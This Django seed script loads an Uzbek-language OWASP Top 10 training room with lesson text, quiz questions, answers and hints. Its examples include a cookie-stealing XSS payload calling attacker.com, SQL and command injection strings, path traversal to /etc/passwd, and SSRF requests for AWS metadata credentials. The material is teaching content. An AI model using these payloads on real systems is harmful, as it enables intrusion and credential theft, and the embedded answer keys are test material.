"""
python manage.py seed_owasp_room
"""
from django.core.management.base import BaseCommand
from rooms.models import Room, Task, Question


ROOM = {
    "slug": "owasp-top10",
    "title": "OWASP Top 10",
    "description": (
        "OWASP tomonidan belgilangan o'nta eng muhim veb-ilovalar xavfsizlik xavflarini o'rganing. "
        "Yo'naltirilgan mashqlar orqali har bir zaiflik kategoriyasini aniqlash, ekspluatatsiya qilish "
        "va bartaraf etishni bilib oling."
    ),
    "difficulty": "medium",
    "has_lab": False,
}

TASKS = [
    {
        "title": "A01 — Buzilgan Kirish Nazorati",
        "order": 1,
        "description": """\
Buzilgan Access Control OWASP Top 10 da **1-o'rinda** turadi va tekshirilgan ilovalarning 94% da uchraydi.

Access control foydalanuvchilar faqat ruxsat berilgan doirada harakat qilishini ta'minlaydi. Buzilishlar olib keladi:

- **IDOR (Insecure Direct Object Reference)** — ID'larni o'zgartirish orqali resurslarga kirish (masalan: `/profile?id=1337`)
- **Imtiyozlarni oshirish** — oddiy foydalanuvchi admin amallari bajarishi
- **Path traversal** — maqsad katalogidan tashqari fayllarni o'qish (masalan: `../../../../etc/passwd`)
- **CORS noto'g'ri sozlanishi** — autentifikatsiyalangan API larga cross-origin kirish

**Hujum misoli:**
```
GET /api/orders/1001   ← sizning buyurtmangiz
GET /api/orders/1002   ← boshqa foydalanuvchi buyurtmasi (ruxsat tekshiruvisiz)
```

**Himoya:** har bir so'rovda server tomonida kirish tekshiruvlarini amalga oshiring; standart holda rad eting; kirish muvaffaqiyatsizliklarini jurnallang.
""",
        "questions": [
            {
                "text": "IDOR nima degan ma'noni anglatadi?",
                "answer": "Insecure Direct Object Reference",
                "hint": "URL yoki parametrlardagi identifikatorlarni o'zgartirish orqali ob'ektlarga kirishni o'z ichiga oladi.",
                "points": 10,
                "order": 1,
            },
            {
                "text": "Server ruxsati bor autentifikatsiyalangan foydalanuvchiga kirish rad etilganda qaysi HTTP status kodini qaytarishi kerak?",
                "answer": "403",
                "hint": "401 — autentifikatsiyalanmagan; bu kod — autentifikatsiyalangan, lekin ruxsatsiz.",
                "points": 10,
                "order": 2,
            },
            {
                "text": "Foydalanuvchi URL'ni /account?id=100 dan /account?id=101 ga o'zgartirib boshqa foydalanuvchi ma'lumotlarini ko'radi. Bu qanday zaiflik?",
                "answer": "IDOR",
                "hint": "Hujumchi identifikatorni o'zgartirish orqali o'ziga tegishli bo'lmagan ob'ektga (account) murojaat qilmoqda.",
                "points": 15,
                "order": 3,
            },
            {
                "text": "Linux tizimlarida path traversal hujumida eng ko'p nishonga olinadigan fayl qaysi?",
                "answer": "/etc/passwd",
                "hint": "U foydalanuvchi hisob ma'lumotlarini o'z ichiga oladi va standart holda barcha uchun o'qiladi.",
                "points": 15,
                "order": 4,
            },
        ],
    },
    {
        "title": "A02 — Kriptografik Xatolar",
        "order": 2,
        "description": """\
Kriptografik Xatolar (avval "Sensitive Data Exposure" deb nomlangan) ma'lumotlarni uzatish va saqlashda himoya zaifliklarini o'z ichiga oladi.

**Keng tarqalgan xatolar:**
- Ma'lumotlarni HTTPS o'rniga **HTTP** orqali uzatish
- **Zaif yoki buzilgan algoritmlardan** foydalanish: MD5, SHA-1, DES, RC4
- **Qattiq kodlangan kalitlar** yoki xavfsiz bo'lmagan kalit saqlash
- Yetarli bo'lmagan **parol xeshlash** (ochiq matn yoki MD5 xeshlarini saqlash)
- TLS sertifikatini **tekshirmaslik**

**Parolni xavfsiz xeshlash** — moslashuvchan bir yo'nalishli funksiyalardan foydalaning:
- **bcrypt**, **Argon2**, **scrypt**, **PBKDF2**

**Zaif vs kuchli misol:**
```python
# Zaif
password_hash = md5(password)

# Kuchli
password_hash = bcrypt(password, rounds=12)
```

**Himoya:** ma'lumotlarni tasnifang; TLS 1.2+ orqali shifrlang; kuchli algoritmlardan foydalaning; sezgir javoblarni keshlamang.
""",
        "questions": [
            {
                "text": "Parollar uchun ishlatilmasligi kerak bo'lgan, kriptografik jihatdan buzilgan xeshlash algoritmi qaysi?",
                "answer": "MD5",
                "hint": "Bu algoritm 128-bitli xesh ishlab chiqaradi va hozir buzilgan hisoblanadi.",
                "points": 10,
                "order": 1,
            },
            {
                "text": "Parol xeshlash musobaqasini (PHC) g'olib bo'lgan va xotiraga talab qo'yuvchi zamonaviy parol xeshlash algoritmi qaysi?",
                "answer": "Argon2",
                "hint": "U 2015 yilda Password Hashing Competition g'olibi sifatida tanlangan.",
                "points": 15,
                "order": 2,
            },
            {
                "text": "2025 yilda veb-ilovalar uchun minimal TLS versiyasi qanday bo'lishi kerak?",
                "answer": "1.2",
                "hint": "TLS 1.0 va 1.1 eskirgan. Minimal tavsiya etilgan versiya shu yoki undan yuqori.",
                "points": 10,
                "order": 3,
            },
            {
                "text": "Rainbow table hujumlarining oldini olish uchun xeshlashdan oldin parolga tasodifiy qiymat qo'shish nima deyiladi?",
                "answer": "salt",
                "hint": "Bu tasodifiy qiymat xesh bilan birga saqlanadi va har bir xeshni noyob qiladi.",
                "points": 10,
                "order": 4,
            },
        ],
    },
    {
        "title": "A03 — Injection (Kiritish Hujumlari)",
        "order": 3,
        "description": """\
Injection hujumlari ishonchsiz ma'lumotlar buyruq yoki so'rovning bir qismi sifatida interpretatorga yuborilganda yuzaga keladi.

**SQL Injection (SQLi)**
```sql
-- Kiritma: ' OR '1'='1
SELECT * FROM users WHERE username='' OR '1'='1' AND password='...'
-- Barcha qatorlarni qaytaradi — autentifikatsiyani chetlab o'tadi
```

**OS Command Injection**
```python
# Zaif
os.system("ping " + user_input)
# Kiritma: "; cat /etc/passwd"
```

**Cross-Site Scripting (XSS)** — boshqa foydalanuvchilar ko'radigan veb-sahifalarga skriptlar kiritish:
```html
<!-- Stored XSS payload -->
<script>document.location='https://attacker.com?c='+document.cookie</script>
```

**SQLi turlari:**

| Tur | Tavsif |
|---|---|
| **In-band** | Natijalar to'g'ridan-to'g'ri qaytariladi (Classic, Error-based) |
| **Blind** | Boolean yoki vaqtga asoslangan xulosalar |
| **Out-of-band** | Ma'lumotlar DNS/HTTP orqali chiqarib yuboriladi |

**Himoya:** parametrlangan so'rovlar / prepared statement'lar; kiritma validatsiyasi; WAF; minimal huquqli DB hisoblari.
""",
        "questions": [
            {
                "text": "Injection hujumida SQL satr kontekstidan chiqib ketish uchun eng ko'p ishlatiladigan belgi qaysi?",
                "answer": "'",
                "hint": "Bu SQL dagi satr literallarini tugatuvchi bitta qo'shtirnoq belgisi.",
                "points": 10,
                "order": 1,
            },
            {
                "text": "SQL injection dan eng samarali himoya usuli qaysi?",
                "answer": "parameterised queries",
                "hint": "Prepared statement deb ham ataladi — ma'lumotlarni koddan ajratadi.",
                "points": 15,
                "order": 2,
            },
            {
                "text": "Zararli skriptni maqsad serverining ma'lumotlar bazasida doimiy saqlaydigan XSS turi qanday?",
                "answer": "Stored",
                "hint": "Reflected XSS dan farqli o'laroq, bu tur saqlanadi va sahifani ko'rgan har bir foydalanuvchiga ta'sir qiladi.",
                "points": 15,
                "order": 3,
            },
            {
                "text": "Vaqtga asoslangan blind SQL injection da kechikish keltirib chiqarish uchun qaysi SQL funktsiyasi keng ishlatiladi?",
                "answer": "SLEEP",
                "hint": "MySQL bu funktsiyadan foydalanadi; PostgreSQL'da pg_sleep. U DB'ni N soniya kutishga majbur qiladi.",
                "points": 15,
                "order": 4,
            },
        ],
    },
    {
        "title": "A04 — Xavfsiz Bo'lmagan Dizayn",
        "order": 4,
        "description": """\
Xavfsiz Bo'lmagan Dizayn (OWASP 2021 da yangi) arxitektura va dizayn kamchiliklaridan kelib chiqadigan xavflarga qaratilgan — amalga oshirish xatolariga emas.

**Asosiy tushunchalar:**

**Threat Modelling** — dizayn bosqichida tahdidlarni aniqlashning tizimli jarayoni:
- **STRIDE:** Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege
- **PASTA:** Process for Attack Simulation and Threat Analysis

**Xavfsiz dizayn naqshlari:**
- Muvaffaqiyatsizlikka xavfsiz munosabat (standart holda rad etish)
- Chuqur himoya (bir nechta xavfsizlik qatlamlari)
- Minimal imtiyoz (faqat zarur kirish huquqlari)
- Vazifalarni bo'lish

**Xavfsiz bo'lmagan dizayn misoli:**
Parolni tiklash jarayoni yangi parolni SMS orqali ochiq matn sifatida yuboradi va tezlikni cheklamaydi — hujumchi hisob qaydnomalarini sanab chiqishi va tiklashlarni ushlab qolishi mumkin.

**Himoya:** dizayn bosqichida xavfsizlik talablaridan foydalaning; yangi funksiyalar uchun tahdidlarni modellang; xavfsiz dizayn naqshlarini qo'llang; foydalanuvchi boshiga resurs iste'molini cheklang.
""",
        "questions": [
            {
                "text": "Xavfsizlik tahdidlarini kategoriyalash uchun STRIDE akronimidan foydalanadigan metodologiya nima?",
                "answer": "Threat Modelling",
                "hint": "Bu jarayon ishlanma bosqichida potensial xavfsizlik tahdidlarini aniqlaydi.",
                "points": 15,
                "order": 1,
            },
            {
                "text": "STRIDE da 'E' harfi nimani anglatadi?",
                "answer": "Elevation of Privilege",
                "hint": "Bu foydalanuvchi kerakligidan ko'proq ruxsat olishi bilan bog'liq hujumlarni o'z ichiga oladi.",
                "points": 15,
                "order": 2,
            },
            {
                "text": "Foydalanuvchilarga faqat vazifalarini bajarish uchun zarur minimal kirish huquqini berishni tavsiya etuvchi xavfsiz dizayn printsipi qanday?",
                "answer": "Least Privilege",
                "hint": "'Need-to-know' ham deyiladi — hisoblarga faqat kerakli ruxsatlar bering.",
                "points": 10,
                "order": 3,
            },
        ],
    },
    {
        "title": "A05 — Xavfsizlik Noto'g'ri Sozlanishi",
        "order": 5,
        "description": """\
Xavfsizlik Noto'g'ri Sozlanishi — tekshirilgan ilovalarning 90% da uchraydigan eng keng tarqalgan muammo.

**Keng tarqalgan noto'g'ri sozlanishlar:**
- O'zgartirilmagan standart login ma'lumotlari (`admin/admin`, `admin/password`)
- Keraksiz funksiyalar yoqilgan (debug rejimi, katalog ro'yxati, foydalanilmagan portlar)
- Stack trace, DB tuzilishi yoki dasturiy ta'minot versiyasini oshkor qiluvchi batafsil xato xabarlari
- Xavfsizlik sarlavhalari yo'q (`X-Frame-Options`, `Content-Security-Policy`, `HSTS`)
- Ommaviy holda ochiq bulutli saqlash (S3, Azure Blob)

**HTTP Xavfsizlik Sarlavhalari:**
```
Strict-Transport-Security: max-age=31536000; includeSubDomains
Content-Security-Policy: default-src 'self'
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
```

**Himoya:** minimal platforma — foydalanilmagan komponentlarni o'chiring; CI/CD da avtomatlashtirilgan konfiguratsiya validatsiyasi; muntazam xavfsizlik skanerlari; standart login ma'lumotlari yo'q.
""",
        "questions": [
            {
                "text": "Saytingizning iframe ichiga joylashtirilishining oldini oluvchi (clickjacking himoyasi) HTTP xavfsizlik sarlavhasi qaysi?",
                "answer": "X-Frame-Options",
                "hint": "Framing hujumlarining oldini olish uchun DENY yoki SAMEORIGIN ga o'rnating.",
                "points": 10,
                "order": 1,
            },
            {
                "text": "Brauzerlarni belgilangan muddat davomida faqat HTTPS orqali ulanishga majbur qiluvchi HTTP javob sarlavhasi qaysi?",
                "answer": "Strict-Transport-Security",
                "hint": "Ko'pincha HSTS deb qisqartiriladi — soniyalarda max-age qiymati bilan o'rnatiladi.",
                "points": 15,
                "order": 2,
            },
            {
                "text": "Batafsil xato sahifalarini oldini olish uchun production ga joylashtirish oldidan False ga o'rnatilishi kerak bo'lgan Django sozlamasi qaysi?",
                "answer": "DEBUG",
                "hint": "True bo'lganda Django to'liq stack trace va sozlamalarni ko'rsatadi — production'da hech qachon.",
                "points": 10,
                "order": 3,
            },
        ],
    },
    {
        "title": "A06 — Zaif va Eskirgan Komponentlar",
        "order": 6,
        "description": """\
Ma'lum zaifliklariga ega komponentlardan (kutubxonalar, freymvorklar, OS paketlari) foydalanish xavf tug'diradi — o'z kodingiz mukammal bo'lsa ham.

**Haqiqiy dunyo misollari:**

| CVE | Tavsif | Ta'sir |
|---|---|---|
| **CVE-2021-44228** | Log4Shell — Log4j da RCE | Minglab Java ilovalar ta'sirlangan |
| **CVE-2014-0160** | Heartbleed — OpenSSL xotira sizib chiqishi | Shaxsiy kalitlarni oshkor qildi |
| **CVE-2017-5638** | Apache Struts — Equifax buzilishi | 147 million yozuv o'g'irlandi |

**SCA (Software Composition Analysis)** vositalari bog'liqliklarni ma'lum CVE'lar uchun skanerlaydi:
- `npm audit` (Node.js)
- `pip-audit` / `safety` (Python)
- OWASP Dependency-Check
- Snyk, Dependabot (GitHub)

**Himoya:** barcha komponentlar va versiyalarni inventarizatsiya qiling; CVE xabarnomalariga obuna bo'ling; CI/CD da SCA'ni avtomatlashtiring; foydalanilmagan bog'liqliklarni olib tashlang.
""",
        "questions": [
            {
                "text": "Apache Log4j dagi Log4Shell masofadan kod bajarish zaifligiga berilgan CVE identifikatori qaysi?",
                "answer": "CVE-2021-44228",
                "hint": "2021 yil dekabr oyida e'lon qilingan — yillar davomida eng kritik zaifliklardan biri.",
                "points": 20,
                "order": 1,
            },
            {
                "text": "Bog'liqlik xavfsizligini skanerlash kontekstida SCA nima degan ma'noni anglatadi?",
                "answer": "Software Composition Analysis",
                "hint": "Bu vositalar loyihangizning uchinchi tomon kutubxonalarini ma'lum zaifliklar uchun tahlil qiladi.",
                "points": 10,
                "order": 2,
            },
            {
                "text": "CVSSv3 qaysi ball oralig'ini Critical deb tasniflaydi?",
                "answer": "9.0-10.0",
                "hint": "Shkala 0 dan 10 gacha; Critical eng yuqori band.",
                "points": 10,
                "order": 3,
            },
        ],
    },
    {
        "title": "A07 — Autentifikatsiya va Identifikatsiya Xatolari",
        "order": 7,
        "description": """\
Autentifikatsiya xatolari hujumchilarga foydalanuvchilarni taqlid qilish, hisoblarni egallash yoki ruxsatsiz kirish imkonini beradi.

**Keng tarqalgan xatolar:**
- **Credential stuffing** — buzilgan login/parol juftlarini avtomatlashtirilgan tekshirish
- **Brute force** — bitta hisob uchun ko'plab parollarni sinab ko'rish
- **Zaif parollar** — murakkablik yoki uzunlik talablarining yo'qligi
- **Session fixation** — hujumchi autentifikatsiyadan oldin ma'lum session ID ni o'rnatadi
- **Session tokenlarining oshkor qilinishi** — URL'larda, jurnallarda yoki brauzer tarixida
- Yuqori qiymatli hisoblarda **MFA yo'qligi**

**Session xavfsizligi:**
```
Set-Cookie: sessionid=abc123; HttpOnly; Secure; SameSite=Strict
```

| Atribut | Maqsad |
|---|---|
| `HttpOnly` | JavaScript kirishini bloklaydi (XSS token o'g'irlashiga qarshi) |
| `Secure` | Faqat HTTPS orqali yuboriladi |
| `SameSite=Strict` | CSRF ni oldini oladi |

**Himoya:** MFA; kuchli parol siyosati; login urinishlarini cheklash; logindan keyin session ID ni almashtirish; autentifikatsiya muvaffaqiyatsizliklarini jurnallash.
""",
        "questions": [
            {
                "text": "Hisoblarga kirish uchun boshqa ma'lumotlar buzilishlaridan olingan login/parol juftlarining katta ma'lumotlar bazasidan foydalanadigan hujum qanday nomlanadi?",
                "answer": "Credential Stuffing",
                "hint": "Brute force'dan farqli o'laroq, bu hujum boshqa ma'lumotlar buzilishlaridan haqiqiy parollarni qayta ishlatadi.",
                "points": 15,
                "order": 1,
            },
            {
                "text": "XSS orqali token o'g'irlashdan himoyalanib, JavaScript'ning session cookie'ni o'qishini oldini oluvchi cookie atributi qaysi?",
                "answer": "HttpOnly",
                "hint": "Barcha session cookie'larga ushbu flag'ni qo'ying — Set-Cookie sarlavhasiga bitta so'z sifatida qo'shiladi.",
                "points": 15,
                "order": 2,
            },
            {
                "text": "MFA nima degan ma'noni anglatadi?",
                "answer": "Multi-Factor Authentication",
                "hint": "Bu bir nechta shaxs tasdiqini talab qiladi — bilasiz, egasiz yoki siz.",
                "points": 10,
                "order": 3,
            },
            {
                "text": "Barcha cross-site so'rovlarda cookie'larni bloklash orqali eng kuchli CSRF himoyasini ta'minlovchi SameSite cookie qiymati qaysi?",
                "answer": "Strict",
                "hint": "Uch variant mavjud: Strict, Lax va None.",
                "points": 10,
                "order": 4,
            },
        ],
    },
    {
        "title": "A08 — Dastur va Ma'lumotlar Yaxlitligi Xatolari",
        "order": 8,
        "description": """\
Ushbu kategoriya (OWASP 2021 da yangi) yaxlitlikni tekshirmasdan dasturiy ta'minot yangilanishlari, CI/CD quvurlari va kritik ma'lumotlar haqidagi farazlarni o'z ichiga oladi.

**Xavfsiz bo'lmagan Deserializatsiya**
Ishonchsiz ma'lumotlarni deserializatsiya qilish til/freymvork ixtiyoriy ob'ekt yaratishga imkon bersa RCE ga olib kelishi mumkin:

```python
# Xavfli — ishonchsiz ma'lumotlarni pickle bilan deserializatsiya qilmang
import pickle
obj = pickle.loads(user_supplied_data)  # RCE mumkin
```

**Supply Chain Hujumlari**
- npm/PyPI'ga typosquatting nomlar bilan zararli paketlarni nashr etish
- Buzilgan build quvurlari zararli kodni kiritadi (**SolarWinds**, **XZ Utils** misollari)

**Subresource Integrity (SRI)**
CDN'da joylashtirilgan skriptlar o'zgartirilmaganligini tekshiring:

```html
<script src="https://cdn.example.com/lib.js"
        integrity="sha384-abc123..."
        crossorigin="anonymous"></script>
```

**Himoya:** dasturiy ta'minot uchun raqamli imzolardan foydalaning; CDN aktivlari uchun SRI'ni tekshiring; CI/CD quvuri kirish nazoratini ko'rib chiqing; ishonchsiz ma'lumotlarni deserializatsiya qilmang.
""",
        "questions": [
            {
                "text": "CDN'da joylashtirilgan skriptlar o'zgartirilmaganligini tasdiqlovchi brauzer mexanizmi — SRI nima degan ma'noni anglatadi?",
                "answer": "Subresource Integrity",
                "hint": "Script va link teglardagi integrity= atributi orqali amalga oshiriladi.",
                "points": 10,
                "order": 1,
            },
            {
                "text": "Deserializatsiya paytida ixtiyoriy kodni bajarish xavfi tufayli ishonchsiz ma'lumotlar bilan HECH QACHON ishlatilmasligi kerak bo'lgan Python serializatsiya moduli qaysi?",
                "answer": "pickle",
                "hint": "Bu Python'ning mahalliy ob'ekt serializatsiya moduli bo'lib, deserializatsiya paytida ixtiyoriy kodni bajarishi mumkin.",
                "points": 15,
                "order": 2,
            },
            {
                "text": "2020 yilgi SolarWinds hujumi supply chain hujumining qanday turining mashhur namunasidir?",
                "answer": "build pipeline",
                "hint": "Hujumchilar to'g'ridan-to'g'ri yakuniy mahsulotni emas, dasturiy ta'minot yangilash/build jarayonini buzishdi.",
                "points": 20,
                "order": 3,
            },
        ],
    },
    {
        "title": "A09 — Xavfsizlik Jurnali va Monitoring Xatolari",
        "order": 9,
        "description": """\
Yetarli jurnallash va monitoring bo'lmasdan, buzilishlar aniqlanmaydi. Ma'lumotlar buzilishini aniqlashning o'rtacha vaqti **204 kun**.

**Nima jurnallanishi shart:**
- Barcha autentifikatsiya hodisalari (muvaffaqiyatli va muvaffaqiyatsiz)
- Kirish nazorati muvaffaqiyatsizliklari
- Server tomonida validatsiya muvaffaqiyatsizliklari
- Administrator amallari
- Kiritma ma'lumotlari bilan API chaqiruvlari

**Jurnallarda bo'lmasligi kerak bo'lgan ma'lumotlar:**
- Parollar yoki login ma'lumotlari
- To'liq kredit karta raqamlari (PAN)
- Session tokenlari
- Operatsion zaruriyatdan ortiq shaxsiy ma'lumotlar (PII)

**Jurnallash formati misoli (strukturalashtirilgan):**
```json
{
  "timestamp": "2025-01-15T10:23:44Z",
  "level": "WARN",
  "event": "auth_failure",
  "user": "ali@example.com",
  "ip": "203.0.113.42",
  "attempts": 5
}
```

> **SIEM** — bir nechta manbadan jurnallarni jamlaydi va hujumlarni aniqlash uchun hodisalarni korrelyatsiya qiladi (Wazuh bunga misol).

**Himoya:** barcha xavfsizlikka oid hodisalarni jurnallang; jurnallarni markazlashtirilgan SIEM'ga yuboring; shubhali naqshlar uchun ogohlantirishlar o'rnating; aniqlash imkoniyatingizni sinovdan o'tkazing.
""",
        "questions": [
            {
                "text": "SIEM nima degan ma'noni anglatadi?",
                "answer": "Security Information and Event Management",
                "hint": "Wazuh bu turdagi platformaga misol — xavfsizlik jurnallarini jamlaydi va tahlil qiladi.",
                "points": 10,
                "order": 1,
            },
            {
                "text": "OWASP ga ko'ra, ilovalar jurnallariga hech qachon yozilmasligi kerak bo'lgan sezgir ma'lumot turi qaysi?",
                "answer": "passwords",
                "hint": "Bu ma'lumotni jurnallash jurnal kirishiga ega har kimga login ma'lumotlarini oshkor qiladi.",
                "points": 10,
                "order": 2,
            },
            {
                "text": "IBM ma'lumotlar buzilishi hisobotiga ko'ra ma'lumotlar buzilishini aniqlashning o'rtacha necha kun davom etadi?",
                "answer": "204",
                "hint": "Bu raqam jurnallash va monitoring nima uchun muhimligini ko'rsatadi — hujumchilar ko'pincha oylab kirish imkoniga ega.",
                "points": 15,
                "order": 3,
            },
            {
                "text": "Xavfsizlik hodisalarini real vaqtda monitoring qilish va ularga javob berish uchun mas'ul bo'lgan jamoa qanday nomlanadi?",
                "answer": "SOC",
                "hint": "Security Operations Centre — SIEM platformalari bilan ishlovchi tahlilchilardan tashkil topgan.",
                "points": 10,
                "order": 4,
            },
        ],
    },
    {
        "title": "A10 — Server Tomonidagi So'rovni Soxtalashtirish (SSRF)",
        "order": 10,
        "description": """\
SSRF — ilova to'g'ri validatsiyasiz foydalanuvchi tomonidan taqdim etilgan kiritma asosida masofaviy resursni yuklashga harakat qilganda yuzaga keladi. Bu hujumchilarga serverning o'zidan so'rovlar yuborishga imkon beradi.

**Asosiy SSRF:**
```
# Ilova foydalanuvchi tomonidan taqdim etilgan URL ni yuklaydi
GET /fetch?url=https://external-site.com/image.jpg  ← normal
GET /fetch?url=http://169.254.169.254/latest/meta-data/  ← SSRF!
```

**Bulut Metadata Endpointi (IMDSv1):**
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```
EC2 instansidan bunga kirish IAM hisoblarini sizib chiqaradi — hujumchilar AWS kirish kalitlarini o'g'irlashi mumkin.

**SSRF ichki tarmoqqa:**
```
GET /fetch?url=http://192.168.1.1/admin   ← ichki admin panel
GET /fetch?url=http://localhost:6379/     ← localhost'dagi Redis
GET /fetch?url=file:///etc/passwd         ← mahalliy faylni o'qish
```

**Ta'sir:** ichki tarmoqni skanerlash, bulut hisoblari o'g'irlash, ichki xizmatlar orqali RCE.

**Himoya:** ruxsat berilgan manzillar uchun allowlist'dan foydalaning; xususiy IP diapazonlarini bloklang (RFC1918); AWS da IMDSv2 ni majburiy qiling; foydalanilmagan URL sxemalarini o'chiring (file://, dict://).
""",
        "questions": [
            {
                "text": "SSRF nima degan ma'noni anglatadi?",
                "answer": "Server-Side Request Forgery",
                "hint": "Server hujumchi nomidan so'rovlar yuborishga aldanadi.",
                "points": 10,
                "order": 1,
            },
            {
                "text": "SSRF hujumlarida ko'pincha nishonga olinadigan AWS Instance Metadata Service (IMDS) qaysi IP manzilda mavjud?",
                "answer": "169.254.169.254",
                "hint": "Bu link-local manzil barcha yirik bulut provayderlari tomonidan instance metadata uchun ishlatiladi.",
                "points": 20,
                "order": 2,
            },
            {
                "text": "SSRF ga qarshi eng samarali nazorat — faqat ruxsat berilgan manzillarni ko'rsatuvchi ro'yxat turi qanday?",
                "answer": "allowlist",
                "hint": "Whitelist ham deyiladi — faqat aniq tasdiqlangan manzillarga so'rovlarga ruxsat bering.",
                "points": 10,
                "order": 3,
            },
            {
                "text": "SSRF hujumlarida serverdan mahalliy fayllarni o'qish uchun ishlatiladigan URL sxemasi (http/https dan tashqari) qaysi?",
                "answer": "file://",
                "hint": "Bu protokol fayllarni to'g'ridan-to'g'ri fayl tizimidan o'qishga imkon beradi: file:///etc/passwd",
                "points": 15,
                "order": 4,
            },
        ],
    },
]


class Command(BaseCommand):
    help = "OWASP Top 10 trening xonasini ma'lumotlar bilan to'ldirish."

    def handle(self, *args, **options):
        room, created = Room.objects.get_or_create(
            slug=ROOM["slug"],
            defaults={
                "title": ROOM["title"],
                "description": ROOM["description"],
                "difficulty": ROOM["difficulty"],
                "has_lab": ROOM["has_lab"],
                "is_active": True,
            },
        )
        if not created:
            room.has_lab = ROOM["has_lab"]
            room.title = ROOM["title"]
            room.description = ROOM["description"]
            room.save(update_fields=["has_lab", "title", "description"])
            self.stdout.write(f"Xona mavjud: {room.title} (yangilandi)")
        else:
            self.stdout.write(self.style.SUCCESS(f"Xona yaratildi: {room.title}"))

        for task_data in TASKS:
            task, t_created = Task.objects.get_or_create(
                room=room,
                order=task_data["order"],
                defaults={
                    "title": task_data["title"],
                    "description": task_data["description"],
                },
            )
            if not t_created:
                task.title = task_data["title"]
                task.description = task_data["description"]
                task.save(update_fields=["title", "description"])
            else:
                self.stdout.write(f"  + Vazifa {task_data['order']}: {task_data['title']}")

            for q_data in task_data.get("questions", []):
                q, q_created = Question.objects.get_or_create(
                    task=task,
                    order=q_data["order"],
                    defaults={
                        "text": q_data["text"],
                        "answer": q_data["answer"],
                        "hint": q_data.get("hint", ""),
                        "points": q_data.get("points", 10),
                    },
                )
                if not q_created:
                    q.text = q_data["text"]
                    q.hint = q_data.get("hint", "")
                    q.save(update_fields=["text", "hint"])
                else:
                    self.stdout.write(f"      S{q_data['order']}: {q_data['text'][:60]}…")

        total = sum(q["points"] for t in TASKS for q in t.get("questions", []))
        self.stdout.write(self.style.SUCCESS(
            f"\nTayyor! '{room.title}' xonasi — {total} ball."
        ))
